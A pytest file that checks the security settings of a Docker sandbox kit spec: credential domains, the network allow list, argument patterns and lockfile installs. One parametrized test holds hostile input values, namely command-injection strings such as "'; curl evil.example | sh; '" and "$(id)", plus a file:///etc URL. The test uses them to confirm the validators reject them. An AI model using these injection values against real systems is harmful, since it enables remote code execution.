"""The Docker Sandboxes kit in sbx/strix/."""

from __future__ import annotations

import re
from pathlib import Path
from typing import Any

import pytest
import yaml


KIT = Path(__file__).resolve().parents[1] / "sbx" / "strix" / "spec.yaml"
_REF = re.compile(r"\$\{\{ kit\.args\.([A-Za-z_][A-Za-z0-9_-]*) \}\}")


def _raw() -> str:
    return KIT.read_text(encoding="utf-8")


def _spec() -> dict[str, Any]:
    return yaml.safe_load(_raw())


def test_kit_identity() -> None:
    spec = _spec()
    assert spec["schemaVersion"] == "2"
    assert spec["kind"] == "sandbox"
    assert spec["name"] == "strix"
    assert spec["sandbox"]["image"]


def test_every_credential_domain_is_allowed() -> None:
    spec = _spec()
    allowed = set(spec["permissions"]["network"]["allow"])
    for credential in spec["credentials"]:
        key = credential["apiKey"]
        assert key["proxyManaged"] is True
        for inject in key["inject"]:
            assert inject["domain"] in allowed
            assert inject["format"].count("%s") == 1


def test_no_target_or_telemetry_hosts_are_preallowed() -> None:
    allowed = _spec()["permissions"]["network"]["allow"]
    assert "**" not in allowed
    assert not any("*" in host for host in allowed)
    assert not any("posthog" in host or "scarf" in host for host in allowed)


def test_every_arg_reference_is_declared_with_a_valid_default() -> None:
    spec = _spec()
    declared = spec["args"]
    used = set(_REF.findall(_raw().split("\nsandbox:", 1)[1]))
    assert used
    assert used <= set(declared)
    for name, decl in declared.items():
        assert re.fullmatch(decl["pattern"], decl["default"]), name


@pytest.mark.parametrize(
    ("arg", "value"),
    [
        ("strixRef", "main'; curl evil.example | sh; '"),
        ("strixRef", "$(id)"),
        ("strixRef", "-uhelper"),
        ("strixRepo", "https://github.com/a/b'; id; '"),
        ("strixRepo", "https://evil.example/a/b"),
        ("strixRepo", "file:///etc"),
    ],
)
def test_arg_patterns_reject_shell_metacharacters(arg: str, value: str) -> None:
    assert not re.fullmatch(_spec()["args"][arg]["pattern"], value)


def test_install_uses_the_lockfile() -> None:
    commands = " ".join(step["command"] for step in _spec()["setup"]["install"])
    assert "uv sync --frozen" in commands
    assert "UV_PYTHON_DOWNLOADS=never" in commands
